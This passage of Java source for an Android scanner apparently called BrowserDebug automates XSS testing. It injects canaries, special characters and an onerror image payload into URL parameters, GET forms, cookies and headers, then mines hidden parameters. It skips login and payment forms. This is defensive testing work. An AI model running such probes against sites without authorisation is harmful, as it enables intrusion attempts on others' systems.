                    + "el.value = " + org.json.JSONObject.quote(payload) + ";"
                    + "f.submit(); return 'ok';})()";
            webView.evaluateJavascript(js, null);
        } else if (key.startsWith("cookie:")) {
            String name = key.substring(7);
            String url = webView.getUrl();
            if (url == null) { xssTestActive = false; advanceScanForStep(scanCurrentId); return; }
            android.webkit.CookieManager.getInstance().setCookie(url, name + "=" + Uri.encode(payload) + "; Path=/");
            android.webkit.CookieManager.getInstance().flush();
            armPendingTest(key, "scanpayload");
            webView.reload();
        } else if (key.equals("header:User-Agent")) {
            if (coverageUaBackup == null) coverageUaBackup = webView.getSettings().getUserAgentString();
            webView.getSettings().setUserAgentString(payload);
            armPendingTest(key, "scanpayload");
            webView.reload();
        } else if (key.equals("header:Referer")) {
            String url = webView.getUrl();
            if (url == null) { xssTestActive = false; advanceScanForStep(scanCurrentId); return; }
            java.util.HashMap<String, String> headers = new java.util.HashMap<>();
            headers.put("Referer", payload);
            armPendingTest(key, "scanpayload");
            webView.loadUrl(url, headers);
        } else if (key.startsWith("json:")) {
            String field = key.substring(5);
            String qField = org.json.JSONObject.quote(field);
            String js = "(function(){var n = 0;"
                    + "document.querySelectorAll('script[type=\"application/json\"]').forEach(function(s){"
                    + "try { var o = JSON.parse(s.textContent); if (" + qField + " in o) { o[" + qField + "] = " + org.json.JSONObject.quote(payload) + "; s.textContent = JSON.stringify(o); n++; } } catch(e){} });"
                    + "return n;})()";
            webView.evaluateJavascript(js, value -> webView.postDelayed(() -> completeScanPayload(key), 1200));
        } else {
            xssTestActive = false;
            advanceScanForStep(scanCurrentId);
        }
    }

    private void completeScanPayload(String key) {
        boolean vuln = xssAlertText != null;
        xssTestActive = false;
        coverageResults.put(key, vuln ? "VULNERABLE — el payload ejecutó JavaScript" : "sin ejecución");
        if (vuln) { scanVuln++; addScanFindingKeyed("xss|" + key, "[ALTO] XSS ejecutado en " + key + " (alert capturado)"); }
        xssAlertText = null;
        if (scanRunning) advanceScanForStep(scanCurrentId);
        else if (activePanel.equals("OWASP")) renderNow();
    }

    private void finishScan() {
        scanRunning = false;
        restorePanelAfterScan();
        StringBuilder out = new StringBuilder();
        // v3.3 (E): resumen con conteos por severidad y reflejos
        // distintos (no envíos), para que el resultado sea legible.
        out.append("Escaneo terminado. Puntos probados: ").append(coverageTested.size())
           .append("  •  Reflejos distintos: ").append(scanReflected)
           .append("  •  Con ejecución XSS: ").append(scanVuln)
           .append("  •  Hallazgos: ").append(scanFindings.size())
           .append(" (ALTO ").append(countScanFindings("[ALTO]"))
           .append(" · MEDIO ").append(countScanFindings("[MEDIO]"))
           .append(" · INFO ").append(countScanFindings("[INFO]"))
           .append(" · BAJO ").append(countScanFindings("[BAJO]")).append(")\n");
        if (scanWafNote != null) out.append("WAF (cobertura): ").append(scanWafNote).append("\n");
        if (scanVuln == 0) out.append("Sin ejecución XSS confirmada. Los reflejos están clasificados por evidencia (INFO salvo caracteres intactos) y la cobertura/WAF está en el Reporte.");
        scanStatus = out.toString();
        if (activePanel.equals("OWASP")) renderNow();
    }

    // ---------- Auto-XSS (v3.9) ----------
    // Inyector: SOLO parámetros de la URL y campos de formularios GET,
    // uno por uno, con un marcador aleatorio por escaneo y variantes con
    // " ' < > / % \ =, recargando la página en cada intento. Los
    // formularios POST, de pago o de login NUNCA se envían: quedan como
    // OMITIDO en el reporte. Detector de reflejo: al cargar, lee el
    // HTML/DOM con JavaScript y busca el marcador, clasificando si sale
    // codificado, sin escapar, o en atributo, texto o script. Detector de
    // ejecución: un flag propio (window.__browserdebug_xss) que pone el
    // payload al correr, más la captura de onJsAlert que ya existía; no
    // depende de que salte un alert visible. Correlación: cada parámetro
    // se une con las peticiones a terceros registradas desde su envío
    // (por ventana de tiempo en el registro de red/CDP).
    private String generateAutoCanary() {
        try {
            byte[] b = new byte[3];
            new java.security.SecureRandom().nextBytes(b);
            StringBuilder out = new StringBuilder("testxss");
            for (byte v : b) out.append(String.format(java.util.Locale.US, "%02x", v));
            return out.toString();
        } catch (Exception e) { return "testxss" + Long.toHexString(System.currentTimeMillis() % 0xffffff); }
    }

    private void maybeAutoScanOnLoad(String url) {
        if (!autoScanOnLoad || scanRunning || autoXssRunning || url == null) return;
        if (!url.startsWith("http://") && !url.startsWith("https://")) return;
        if (url.equals(lastAutoScanUrl)) return;
        if (coveragePendingTest != null || autoXssPendingKey != null) return;
        final String target = url;
        webView.postDelayed(() -> {
            if (!autoScanOnLoad || scanRunning || autoXssRunning) return;
            if (webView.getUrl() == null || !webView.getUrl().equals(target)) return;
            if (target.equals(lastAutoScanUrl)) return;
            lastAutoScanUrl = target;
            startAutoXssScan(true);
        }, 900);
    }

    private void startAutoXssScan(boolean automatic) {
        if (autoXssRunning || scanRunning) return;
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        autoXssRunning = true;
        autoXssUrl = webView.getUrl();
        autoXssCanary = generateAutoCanary();
        autoXssEntries.clear();
        autoXssExecKeys.clear();
        autoXssExecPhase = false;
        autoXssIndex = 0;
        autoXssExecIndex = 0;
        autoXssPendingKey = null;
        autoXssPendingKind = null;
        autoXssResults.clear();
        autoXssEvidence.clear();
        autoXssLeaks.clear();
        autoXssFindings.clear();
        autoXssNotReflected = 0; autoXssEncoded = 0; autoXssUnescaped = 0; autoXssExecuted = 0; autoXssOmitted = 0;
        collapsePanelForScan();
        autoXssStatus = "Auto-XSS" + (automatic ? " automático" : "") + " iniciado en " + shortUrl(autoXssUrl) + " · canario aleatorio «" + autoXssCanary + "» · descubriendo entradas…";
        termPrint("$ auto-xss " + shortUrl(autoXssUrl) + " · canario " + autoXssCanary + (automatic ? " (automático al cargar)" : ""), NEON_BLUE);
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
        discoverAutoXssEntries();
    }

    private void stopAutoXssScan() {
        if (!autoXssRunning) return;
        autoXssRunning = false;
        xssTestActive = false;
        autoXssPendingKey = null;
        autoXssPendingKind = null;
        autoXssStatus = "Auto-XSS detenido por el usuario en " + shortUrl(autoXssUrl) + " · canario «" + autoXssCanary + "».";
        termPrint("$ auto-xss detenido por el usuario", Color.rgb(255, 205, 100));
        restorePanelAfterScan();
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
    }

    private void discoverAutoXssEntries() {
        String js = "JSON.stringify((function(){"
                + "var params = [];"
                + "try { new URLSearchParams(location.search).forEach(function(v, k){ if (params.indexOf(k) < 0) params.push(k); }); } catch(e){}"
                + "var forms = [];"
                + "var bad = /pass|contrase|card|tarjeta|cvv|cvc|pago|pagar|deposit|checkout|login|signin|amount|importe|monto|cuenta|clabe|spei|titular|expir/i;"
                + "var badAction = /pago|deposit|checkout|pay|login|signin/i;"
                + "for (var i = 0; i < document.forms.length; i++) {"
                + "var f = document.forms[i]; var fields = []; var hasPassword = false; var hasPayment = false;"
                + "if (badAction.test(f.action || '')) hasPayment = true;"
                + "for (var j = 0; j < f.elements.length; j++) { var el = f.elements[j]; if (!el.name) continue;"
                + "if (el.type === 'password') hasPassword = true;"
                + "if (bad.test(el.name) || bad.test(el.id || '') || bad.test(el.type || '')) hasPayment = true;"
                + "if (el.type !== 'submit' && el.type !== 'button' && el.type !== 'hidden' && el.type !== 'file' && el.type !== 'checkbox' && el.type !== 'radio') fields.push({name: el.name, type: el.type || 'text'});"
                + "}"
                + "forms.push({method: (f.method || 'get').toLowerCase(), hasPassword: hasPassword, hasPayment: hasPayment, fields: fields});"
                + "}"
                + "return {getParams: params, forms: forms};"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            if (!autoXssRunning) return;
            parseAutoXssEntries(unquote(value));
            runNextAutoXssEntry();
        });
    }

    private void parseAutoXssEntries(String json) {
        int tested = 0;
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            org.json.JSONArray params = data.optJSONArray("getParams");
            if (params != null) {
                for (int i = 0; i < params.length() && tested < AUTO_XSS_MAX_ENTRIES; i++) {
                    String p = params.optString(i);
                    if (p != null && !p.isEmpty()) { autoXssEntries.add("get:" + p); tested++; }
                }
            }
            org.json.JSONArray forms = data.optJSONArray("forms");
            if (forms != null) {
                for (int i = 0; i < forms.length(); i++) {
                    org.json.JSONObject form = forms.optJSONObject(i);
                    if (form == null) continue;
                    String method = form.optString("method", "get").toUpperCase(java.util.Locale.ROOT);
                    boolean hasPassword = form.optBoolean("hasPassword");
                    boolean hasPayment = form.optBoolean("hasPayment");
                    org.json.JSONArray fields = form.optJSONArray("fields");
                    if (fields == null) continue;
                    for (int j = 0; j < fields.length(); j++) {
                        org.json.JSONObject field = fields.optJSONObject(j);
                        if (field == null) continue;
                        String name = field.optString("name");
                        if (name == null || name.isEmpty()) continue;
                        String key = "form:" + i + ":" + name + ":" + method;
                        if (!"GET".equals(method)) {
                            autoXssResults.put(key, "OMITIDO — formulario POST, no enviado (sin login ni pago)");
                            autoXssOmitted++;
                            continue;
                        }
                        if (hasPassword || hasPayment) {
                            autoXssResults.put(key, "OMITIDO — formulario de pago/login, no enviado");
                            autoXssOmitted++;
                            continue;
                        }
                        if (tested < AUTO_XSS_MAX_ENTRIES) { autoXssEntries.add(key); tested++; }
                    }
                }
            }
        } catch (Exception ignored) { }
        autoXssStatus = "Auto-XSS · canario «" + autoXssCanary + "» · " + autoXssEntries.size() + " entrada(s) a probar (máx. " + AUTO_XSS_MAX_ENTRIES + ")" + (autoXssOmitted > 0 ? " · " + autoXssOmitted + " omitida(s) (POST/pago/login)" : "") + ".";
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
    }

    private void runNextAutoXssEntry() {
        if (!autoXssRunning) return;
        if (autoXssIndex < autoXssEntries.size()) {
            String key = autoXssEntries.get(autoXssIndex);
            autoXssIndex++;
            sendAutoXssValue(key, autoXssCanary + AUTO_XSS_PROBE_CHARS, "reflect");
            return;
        }
        if (!autoXssExecPhase) {
            autoXssExecPhase = true;
            for (java.util.Map.Entry<String, String> e : autoXssResults.entrySet()) {
                if (autoXssExecKeys.size() >= AUTO_XSS_MAX_PAYLOADS) break;
                if (e.getValue() != null && e.getValue().startsWith("SIN ESCAPAR")) autoXssExecKeys.add(e.getKey());
            }
            autoXssExecIndex = 0;
            if (autoXssExecKeys.isEmpty()) { finishAutoXssScan(); return; }
        }
        if (autoXssExecIndex < autoXssExecKeys.size()) {
            String key = autoXssExecKeys.get(autoXssExecIndex);
            autoXssExecIndex++;
            xssAlertText = null;
            xssTestActive = true;
            sendAutoXssValue(key, "<img src=x onerror=\"window.__browserdebug_xss=1\">", "exec");
            return;
        }
        finishAutoXssScan();
    }

    private void sendAutoXssValue(String key, String value, String kind) {
        autoXssPendingKey = key;
        autoXssPendingKind = kind;
        synchronized (networkRecords) { autoXssPendingNetStart = networkRecords.size(); }
        synchronized (cdpNetworkRecords) { autoXssPendingCdpStart = cdpNetworkRecords.size(); }
        armAutoXssWatchdog(key, kind);
        autoXssStatus = "Auto-XSS · probando " + key + " (" + kind + ") · canario «" + autoXssCanary + "»…";
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
        if (key.startsWith("get:")) {
            String name = key.substring(4);
            String js = "(function(){var u = new URL(location.href); u.searchParams.set(" + org.json.JSONObject.quote(name) + ", " + org.json.JSONObject.quote(value) + "); location.href = u.toString();})()";
            webView.evaluateJavascript(js, null);
        } else if (key.startsWith("form:")) {
            String[] parts = key.split(":", 4);
            if (parts.length < 4 || !"GET".equals(parts[3])) { autoXssPendingKey = null; runNextAutoXssEntry(); return; }
            String js = "(function(){var f = document.forms[" + parts[1] + "]; if (!f) return 'sin formulario';"
                    + "var els = f.elements[" + org.json.JSONObject.quote(parts[2]) + "];"
                    + "if (!els) return 'sin campo';"
                    + "var el = (els.length !== undefined && els.tagName === undefined) ? els[0] : els;"
                    + "el.value = " + org.json.JSONObject.quote(value) + ";"
                    + "f.submit(); return 'ok';})()";
            webView.evaluateJavascript(js, null);
        } else {
            autoXssPendingKey = null;
            runNextAutoXssEntry();
        }
    }

    private void armAutoXssWatchdog(final String key, final String kind) {
        webView.postDelayed(() -> {
            if (!autoXssRunning || autoXssPendingKey == null || !autoXssPendingKey.equals(key)) return;
            autoXssPendingKey = null;
            autoXssPendingKind = null;
            xssTestActive = false;
            autoXssResults.put(key, "SIN RESPUESTA — la página no terminó de cargar tras 15 s; punto saltado");
            autoXssNotReflected++;
            termPrint("$ auto-xss " + key + " → sin respuesta (15 s)", Color.rgb(255, 205, 100));
            runNextAutoXssEntry();
        }, 15000);
    }

    private void analyzeAutoXssReflection(String key) {
        String js = "JSON.stringify((function(){"
                + "var html = document.documentElement.outerHTML;"
                + "var token = " + org.json.JSONObject.quote(autoXssCanary) + ";"
                + "var idx = html.indexOf(token);"
                + "if (idx < 0) return {found: false};"
                + "var before = html.slice(Math.max(0, idx - 150), idx);"
                + "var after = html.slice(idx + token.length, idx + token.length + 60);"
                + "var ctx = 'texto';"
                + "var co = before.lastIndexOf('<!--'); var cc = before.lastIndexOf('-->');"
                + "if (co > cc) { ctx = 'comentario'; } else {"
                + "var lt = before.lastIndexOf('<'); var gt = before.lastIndexOf('>');"
                + "if (lt > gt) { ctx = 'atributo'; } else {"
                + "var tags = before.match(/<([a-zA-Z][a-zA-Z0-9]*)\\b[^>]*>/g);"
                + "var last = tags ? tags[tags.length - 1] : '';"
                + "if (/^<script/i.test(last)) ctx = 'script';"
                + "else if (/^<style/i.test(last)) ctx = 'css';"
                + "var ti = before.lastIndexOf('<title'); var tc = before.lastIndexOf('</title>');"
                + "if (ti > tc) ctx = 'titulo';"
                + "} }"
                + "return {found: true, ctx: ctx, snippet: before.slice(-70) + token + after.slice(0, 50), after: after};"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            if (!autoXssRunning) return;
            handleAutoXssReflectionResult(key, unquote(value));
        });
    }

    private void handleAutoXssReflectionResult(String key, String json) {
        String status;
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            if (!data.optBoolean("found")) {
                status = "NO REFLEJADO — el marcador no aparece en el HTML/DOM";
                autoXssNotReflected++;
            } else {
                String ctx = data.optString("ctx", "texto");
                String after = data.optString("after", "");
                String snippet = data.optString("snippet", "");
                autoXssEvidence.put(key, snippet);
                // Clasificación de los caracteres de la sonda tras el
                // marcador: intactos (sin escapar), codificados (%3C,
                // &lt;…) o eliminados. El marcador alfanumérico no cambia
                // al codificarse, así que la prueba está en los caracteres.
                java.util.ArrayList<String> intact = new java.util.ArrayList<>();
                java.util.ArrayList<String> encoded = new java.util.ArrayList<>();
                String[][] probe = {
                        {"\"", "&quot;", "&#34;", "%22"}, {"'", "&#39;", "&#x27;", "%27"},
                        {"<", "&lt;", "%3C", ""}, {">", "&gt;", "%3E", ""},
                        {"/", "&#47;", "%2F", ""}, {"%", "%25", "", ""},
                        {"\\", "%5C", "", ""}, {"=", "%3D", "&#61;", ""}
                };
                for (String[] row : probe) {
                    // El '%' es autorreferencial: su forma codificada
                    // (%25) contiene el propio carácter, así que se
                    // comprueba lo codificado primero; en el resto, la
                    // forma codificada nunca contiene el carácter crudo.
                    if ("%".equals(row[0])) {
                        if (after.contains("%25")) encoded.add(row[0]);
                        else if (after.contains("%")) intact.add(row[0]);
                        continue;
                    }
                    if (after.contains(row[0])) intact.add(row[0]);
                    else if ((!row[1].isEmpty() && after.contains(row[1])) || (!row[2].isEmpty() && after.contains(row[2])) || (!row[3].isEmpty() && after.contains(row[3]))) encoded.add(row[0]);
                }
                String leaks = findThirdPartyLeaksSince(autoXssCanary);
                if (!leaks.isEmpty()) autoXssLeaks.put(key, leaks);
                String leakNote = leaks.isEmpty() ? " · sin fuga a terceros en el registro" : " · fuga a terceros: " + leaks;
                if (!intact.isEmpty()) {
                    status = "SIN ESCAPAR — reflejado en " + contextName(ctx) + " con caracteres intactos (" + android.text.TextUtils.join(" ", intact) + ")" + leakNote;
                    autoXssUnescaped++;
                    autoXssFindings.add("[MEDIO] Auto-XSS: «" + key + "» refleja el marcador sin escapar en " + contextName(ctx) + " · canario «" + autoXssCanary + "»");
                } else {
                    status = "REFLEJADO CODIFICADO — reflejado en " + contextName(ctx) + ", caracteres codificados (" + android.text.TextUtils.join(" ", encoded) + ")" + leakNote;
                    autoXssEncoded++;
                }
            }
        } catch (Exception e) {
            status = "NO REFLEJADO — no se pudo analizar el reflejo: " + json;
            autoXssNotReflected++;
        }
        autoXssResults.put(key, status);
        termPrint("$ auto-xss " + key + " → " + status.split(" — ")[0], status.startsWith("SIN ESCAPAR") ? Color.rgb(255, 205, 100) : Color.rgb(215, 220, 230));
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
        runNextAutoXssEntry();
    }

    private void analyzeAutoXssExecution(String key) {
        final boolean alertFired = xssAlertText != null;
        String js = "JSON.stringify({flag: !!window.__browserdebug_xss})";
        webView.evaluateJavascript(js, value -> {
            if (!autoXssRunning) return;
            handleAutoXssExecutionResult(key, unquote(value), alertFired);
        });
    }

    private void handleAutoXssExecutionResult(String key, String json, boolean alertFired) {
        boolean executed = alertFired;
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            if (data.optBoolean("flag")) executed = true;
        } catch (Exception ignored) { }
        xssTestActive = false;
        String base = autoXssResults.get(key);
        if (executed) {
            autoXssExecuted++;
            autoXssResults.put(key, (base == null ? "SIN ESCAPAR" : base) + " → EJECUTADO (JavaScript corrió: flag propio" + (alertFired ? " + alert capturado" : "") + ")");
            autoXssFindings.add("[ALTO] XSS ejecutado en «" + key + "» (auto-XSS v3.9, canario «" + autoXssCanary + "»)");
            addScanFindingKeyed("autoxss|xss|" + key, "[ALTO] XSS ejecutado en «" + key + "» (auto-XSS v3.9)");
            termPrint("$ auto-xss " + key + " → EJECUTADO", Color.rgb(255, 120, 120));
        } else {
            autoXssResults.put(key, (base == null ? "SIN ESCAPAR" : base) + " → sin ejecución (payload reflejado sin correr)");
            termPrint("$ auto-xss " + key + " → sin ejecución", Color.rgb(215, 220, 230));
        }
        xssAlertText = null;
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
        runNextAutoXssEntry();
    }

    // Correlación con el log: hosts de terceros cuyas peticiones, desde
    // el envío de este parámetro, contienen el canario. La ventana es por
    // índice en el registro (networkRecords + CDP), no por todo el log.
    private String findThirdPartyLeaksSince(String token) {
        if (token == null || token.isEmpty() || webView == null || webView.getUrl() == null) return "";
        String pageHost = null;
        try { pageHost = Uri.parse(webView.getUrl()).getHost(); } catch (Exception ignored) { }
        java.util.LinkedHashSet<String> hosts = new java.util.LinkedHashSet<>();
        synchronized (networkRecords) {
            for (int i = Math.min(autoXssPendingNetStart, networkRecords.size()); i < networkRecords.size(); i++) {
                String rec = networkRecords.get(i);
                if (rec != null && rec.contains(token)) { String h = networkEntryHost(rec); if (h != null && !h.equals(pageHost)) hosts.add(h); }
            }
        }
        synchronized (cdpNetworkRecords) {
            for (int i = Math.min(autoXssPendingCdpStart, cdpNetworkRecords.size()); i < cdpNetworkRecords.size(); i++) {
                String rec = cdpNetworkRecords.get(i);
                if (rec != null && rec.contains(token)) { String h = networkEntryHost(rec); if (h != null && !h.equals(pageHost)) hosts.add(h); }
            }
        }
        return android.text.TextUtils.join(", ", hosts);
    }

    private void finishAutoXssScan() {
        autoXssRunning = false;
        xssTestActive = false;
        autoXssPendingKey = null;
        autoXssPendingKind = null;
        int tested = autoXssEntries.size();
        autoXssStatus = "Auto-XSS terminado · canario «" + autoXssCanary + "» · entradas probadas: " + tested
                + " · no reflejado: " + autoXssNotReflected + " · reflejado codificado: " + autoXssEncoded
                + " · sin escapar: " + autoXssUnescaped + " · con ejecución XSS: " + autoXssExecuted
                + " · omitidos (POST/pago/login): " + autoXssOmitted
                + (autoXssExecuted > 0 ? " · ¡XSS EJECUTADO! Revisa Hallazgos." : " · sin ejecución XSS confirmada.");
        termPrint("$ auto-xss terminado · no reflejado " + autoXssNotReflected + " · codificado " + autoXssEncoded + " · sin escapar " + autoXssUnescaped + " · ejecutado " + autoXssExecuted, autoXssExecuted > 0 ? Color.rgb(255, 120, 120) : Color.rgb(105, 205, 150));
        restorePanelAfterScan();
        if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow();
    }

    private String buildAutoXssReportText() {
        StringBuilder out = new StringBuilder();
        out.append("BrowserDebug · reporte auto-XSS v3.9\n");
        out.append("URL: ").append(autoXssUrl == null ? "sin página" : autoXssUrl).append("\n");
        out.append("Fecha: ").append(new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date())).append("\n");
        out.append("Canario aleatorio: ").append(autoXssCanary == null ? "-" : autoXssCanary).append("\n");
        out.append("Sonda de caracteres: ").append(AUTO_XSS_PROBE_CHARS).append("\n");
        out.append("Resumen: probadas ").append(autoXssEntries.size()).append(" · no reflejado ").append(autoXssNotReflected)
           .append(" · codificado ").append(autoXssEncoded).append(" · sin escapar ").append(autoXssUnescaped)
           .append(" · ejecutado ").append(autoXssExecuted).append(" · omitidos ").append(autoXssOmitted).append("\n\n");
        out.append("Por parámetro y payload:\n");
        for (java.util.Map.Entry<String, String> e : autoXssResults.entrySet()) {
            out.append("• ").append(e.getKey()).append(": ").append(e.getValue()).append("\n");
            String ev = autoXssEvidence.get(e.getKey());
            if (ev != null) out.append("  evidencia: …").append(ev).append("…\n");
            String lk = autoXssLeaks.get(e.getKey());
            if (lk != null) out.append("  fuga a terceros: ").append(lk).append("\n");
        }
        if (!autoXssFindings.isEmpty()) {
            out.append("\nHallazgos:\n");
            for (String f : autoXssFindings) out.append("• ").append(f).append("\n");
        }
        out.append("\nNota: solo marcadores benignos; no se enviaron formularios POST, de pago ni de login.\n");
        return out.toString();
    }

    private String buildAutoXssReportJson() {
        try {
            org.json.JSONObject root = new org.json.JSONObject();
            root.put("app", "BrowserDebug");
            root.put("version", "3.9");
            root.put("tool", "auto-xss");
            root.put("url", autoXssUrl == null ? "" : autoXssUrl);
            root.put("date", new java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(new java.util.Date()));
            root.put("canary", autoXssCanary == null ? "" : autoXssCanary);
            root.put("probeChars", AUTO_XSS_PROBE_CHARS);
            org.json.JSONObject summary = new org.json.JSONObject();
            summary.put("tested", autoXssEntries.size());
            summary.put("notReflected", autoXssNotReflected);
            summary.put("encoded", autoXssEncoded);
            summary.put("unescaped", autoXssUnescaped);
            summary.put("executed", autoXssExecuted);
            summary.put("omitted", autoXssOmitted);
            root.put("summary", summary);
            org.json.JSONArray results = new org.json.JSONArray();
            for (java.util.Map.Entry<String, String> e : autoXssResults.entrySet()) {
                org.json.JSONObject row = new org.json.JSONObject();
                row.put("entry", e.getKey());
                row.put("status", e.getValue());
                if (autoXssEvidence.get(e.getKey()) != null) row.put("evidence", autoXssEvidence.get(e.getKey()));
                if (autoXssLeaks.get(e.getKey()) != null) row.put("thirdPartyLeaks", autoXssLeaks.get(e.getKey()));
                results.put(row);
            }
            root.put("results", results);
            org.json.JSONArray findings = new org.json.JSONArray();
            for (String f : autoXssFindings) findings.put(f);
            root.put("findings", findings);
            return root.toString(2);
        } catch (Exception e) { return "{\"error\":\"no se pudo generar el JSON: " + e.getMessage() + "\"}"; }
    }

    private void exportAutoXssReport(boolean asJson) {
        String text = asJson ? buildAutoXssReportJson() : buildAutoXssReportText();
        Intent intent = new Intent(Intent.ACTION_SEND);
        intent.setType("text/plain");
        intent.putExtra(Intent.EXTRA_SUBJECT, "BrowserDebug · reporte auto-XSS v3.9");
        intent.putExtra(Intent.EXTRA_TEXT, text);
        startActivity(Intent.createChooser(intent, "Exportar reporte auto-XSS (" + (asJson ? "json" : "txt") + ")"));
    }

    private void showParamMinerPanel() {
        addPanelText("Param Miner · parámetros ocultos", NEON_BLUE_HEADING);
        addPanelText("Descubre parámetros que el backend acepta aunque no se vean en la interfaz móvil. Solo GET contra la página actual, con un canario aleatorio como valor; los endpoints POST quedan como OMITIDO y nunca se envían formularios de pago ni de login. Máx. 50 candidatos por escaneo, con pausa entre peticiones y botón Detener.", Color.LTGRAY);
        addPanelButton(paramMinerRunning ? "Detener Param Miner" : "Iniciar Param Miner", v -> { if (paramMinerRunning) stopParamMiner(); else startParamMiner(); });
        if (paramMinerStatus != null) addPanelText(paramMinerStatus, Color.WHITE);
        if (!paramMinerSource.isEmpty()) {
            java.util.LinkedHashMap<String, Integer> bySource = new java.util.LinkedHashMap<>();
            for (String s : paramMinerSource.values()) { Integer n = bySource.get(s); bySource.put(s, (n == null ? 0 : n) + 1); }
            StringBuilder out = new StringBuilder("Fuentes (" + paramMinerSource.size() + " candidato(s)):\n");
            for (java.util.Map.Entry<String, Integer> e : bySource.entrySet()) out.append("• ").append(e.getKey()).append(": ").append(e.getValue()).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (!paramMinerResults.isEmpty()) {
            StringBuilder out = new StringBuilder("Resultados por parámetro:\n");
            for (java.util.Map.Entry<String, String> e : paramMinerResults.entrySet()) {
                String s = paramMinerSource.get(e.getKey());
                out.append("• ").append(e.getKey()).append(" [").append(s == null ? "?" : s).append("]: ").append(e.getValue()).append("\n");
                String ev = paramMinerEvidence.get(e.getKey());
                if (ev != null && !ev.isEmpty()) out.append("  evidencia: ").append(ev).append("\n");
                String ep = paramMinerEndpoint.get(e.getKey());
                if (ep != null) out.append("  endpoint: ").append(ep).append("\n");
            }
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (!paramMinerOmittedList.isEmpty()) {
            StringBuilder out = new StringBuilder("Omitidos (POST, no enviados):\n");
            for (String o : paramMinerOmittedList) out.append("• ").append(o).append("\n");
            addPanelText(out.toString(), Color.LTGRAY);
        }
        if (!paramMinerFindings.isEmpty()) {
            StringBuilder out = new StringBuilder("Hallazgos Param Miner:\n");
            for (String f : paramMinerFindings) out.append("• ").append(f).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        if (!paramMinerResults.isEmpty()) {
            addPanelButton("Exportar reporte Param Miner (txt)", v -> exportParamMinerReport(false));
            addPanelButton("Exportar reporte Param Miner (json)", v -> exportParamMinerReport(true));
        }
    }

    private void startParamMiner() {
        if (paramMinerRunning) return;
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        String url = webView.getUrl();
        if (!url.startsWith("http://") && !url.startsWith("https://")) { Toast.makeText(this, "Param Miner solo funciona con páginas http(s)", Toast.LENGTH_SHORT).show(); return; }
        paramMinerRunning = true;
        paramMinerUrl = url;
        paramMinerCanary = generateAutoCanary();
        paramMinerSource.clear(); paramMinerResults.clear(); paramMinerEvidence.clear(); paramMinerEndpoint.clear();
        paramMinerOmittedList.clear(); paramMinerFindings.clear(); paramMinerKnown.clear(); paramMinerAllowedHosts.clear();
        paramMinerRequests = 0; paramMinerAccepted = 0; paramMinerReflected = 0; paramMinerIgnored = 0; paramMinerOmitted = 0;
        paramMinerBaselineCode = -1; paramMinerBaselineLen = -1;
        try { String h = Uri.parse(url).getHost(); if (h != null) paramMinerAllowedHosts.add(h); } catch (Exception ignored) { }
        collapsePanelForScan();
        paramMinerStatus = "Param Miner iniciado en " + shortUrl(url) + " · canario «" + paramMinerCanary + "» · descubriendo candidatos…";
        termPrint("$ param-miner " + shortUrl(url) + " · canario " + paramMinerCanary, NEON_BLUE);
        if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL")) renderNow();
        collectParamMinerCandidates();
    }

    private void stopParamMiner() {
        if (!paramMinerRunning) return;
        paramMinerRunning = false;
        paramMinerStatus = "Param Miner detenido por el usuario en " + shortUrl(paramMinerUrl) + " · canario «" + paramMinerCanary + "».";
        termPrint("$ param-miner detenido por el usuario", Color.rgb(255, 205, 100));
        restorePanelAfterScan();
        if (activePanel.equals("PARAMMINER") || activePanel.equals("TERMINAL")) renderNow();
    }

    private boolean paramMinerAddCandidate(String name, String source) {
        if (name == null) return false;
        String n = name.trim();
        if (n.isEmpty() || n.length() > 32) return false;
        if (!n.matches("[a-zA-Z_][a-zA-Z0-9_\\-.]{0,31}")) return false;
        if (paramMinerKnown.contains(n) || paramMinerSource.containsKey(n)) return false;
        if (paramMinerSource.size() >= PARAM_MINER_MAX_CANDIDATES) return false;
        paramMinerSource.put(n, source);
        return true;
    }

    private void paramMinerAddOmitted(String label) {
        if (label == null || label.isEmpty()) return;
        if (!paramMinerOmittedList.contains(label)) { paramMinerOmittedList.add(label); paramMinerOmitted++; }
    }

    private java.util.ArrayList<String> paramMinerUrlsIn(String text) {
        java.util.ArrayList<String> out = new java.util.ArrayList<>();
        if (text == null) return out;
        int i = 0;
        while (true) {
            int h = text.indexOf("http://", i);
            int s = text.indexOf("https://", i);
            int start = -1;
            if (h >= 0 && (s < 0 || h < s)) start = h;
            else if (s >= 0) start = s;
            else break;
            int end = start;
            while (end < text.length()) {
                char c = text.charAt(end);
                if (c == ' ' || c == '\n' || c == '\r' || c == '\t' || c == '"' || c == '\'' || c == ')') break;
                end++;
            }
            out.add(text.substring(start, end));
            i = end;
        }
        return out;
    }

    private void paramMinerExtractBundleNames(String src) {
        if (src == null) return;
        java.util.regex.Pattern[] patterns = {
            java.util.regex.Pattern.compile("[\"']([a-zA-Z_][a-zA-Z0-9_]{2,30})[\"']\\s*:"),
            java.util.regex.Pattern.compile("[?&]([a-zA-Z_][a-zA-Z0-9_]{1,30})="),
            java.util.regex.Pattern.compile("(?:get|set|has)\\(\\s*[\"']([a-zA-Z_][a-zA-Z0-9_]{1,30})[\"']")
        };
        for (java.util.regex.Pattern p : patterns) {
            java.util.regex.Matcher m = p.matcher(src);
            while (m.find()) {
